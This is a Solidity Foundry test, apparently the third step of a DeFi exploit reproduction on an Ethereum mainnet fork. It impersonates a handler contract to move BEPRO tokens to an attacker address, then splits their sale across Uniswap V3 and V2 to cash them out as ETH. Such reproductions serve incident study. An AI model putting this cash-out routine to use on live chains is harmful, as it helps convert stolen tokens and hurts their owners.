// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;
interface Vm { function createSelectFork(string calldata) external returns(uint256); function prank(address) external; function startPrank(address) external; function stopPrank() external; function deal(address,uint256) external; }
interface IERC20 { function balanceOf(address) external view returns(uint256); function approve(address,uint256) external returns(bool); function transfer(address,uint256) external returns(bool); }
interface IWETH { function balanceOf(address) external view returns(uint256); }
interface IUniV2 { function swapExactTokensForETH(uint256,uint256,address[] calldata,address,uint256) external returns(uint256[] memory); }
interface ISwapRouter02 {
 struct ExactInputSingleParams { address tokenIn; address tokenOut; uint24 fee; address recipient; uint256 amountIn; uint256 amountOutMinimum; uint160 sqrtPriceLimitX96; }
 function exactInputSingle(ExactInputSingleParams calldata) external payable returns (uint256);
 function unwrapWETH9(uint256,address) external payable;
 function multicall(uint256,bytes[] calldata) external payable returns (bytes[] memory);
}
contract Step3Test {
 Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));
 address constant BEPRO=0xCF3C8Be2e2C42331Da80EF210e9B1b307C03d36A;
 address constant WETH=0xC02aaA39b223FE8D0A0e5C4F27eAD9083C756Cc2;
 address constant V2=0x7a250d5630B4cF539739dF2C5dAcb4c659F2488D;
 address constant V3=0x68b3465833fb72A70ecDF485E0e4C7bD8665Fc45;
 address constant ATT=0x000000000000000000000000000000000000bEEF;
 address constant HANDLER=0xEa31ca828F53A41bA2864FA194bb8A2d3f11C0C0;
 function test_step3_split_sell() public {
  vm.createSelectFork("https://ethereum-rpc.publicnode.com");
  vm.deal(ATT,0);
  uint256 bal=4741357549016388721414252;
  vm.prank(HANDLER);
  IERC20(BEPRO).transfer(ATT, bal);
  vm.startPrank(ATT);
  uint256 v3Part=bal*6742/10000;
  uint256 v2Part=bal-v3Part;
  IERC20(BEPRO).approve(V3, type(uint256).max);
  IERC20(BEPRO).approve(V2, v2Part);
  uint160 minOut=60000000000000000;
  bytes[] memory calls=new bytes[](2);
  calls[0]=abi.encodeCall(ISwapRouter02.exactInputSingle,(ISwapRouter02.ExactInputSingleParams({tokenIn:BEPRO,tokenOut:WETH,fee:3000,recipient:V3,amountIn:v3Part,amountOutMinimum:minOut,sqrtPriceLimitX96:0})));
  calls[1]=abi.encodeCall(ISwapRouter02.unwrapWETH9,(minOut,ATT));
  ISwapRouter02(V3).multicall(block.timestamp+900,calls);
  address[] memory path=new address[](2); path[0]=BEPRO; path[1]=WETH;
  IUniV2(V2).swapExactTokensForETH(v2Part,28800000000000000,path,ATT,block.timestamp+900);
  vm.stopPrank();
  uint256 ethBal=ATT.balance;
  require(ethBal>80000000000000000,"too little eth");
  emit log_named_uint("eth_out",ethBal);
 }
 event log_named_uint(string key, uint256 val);
}
// fix missing startPrank in Vm
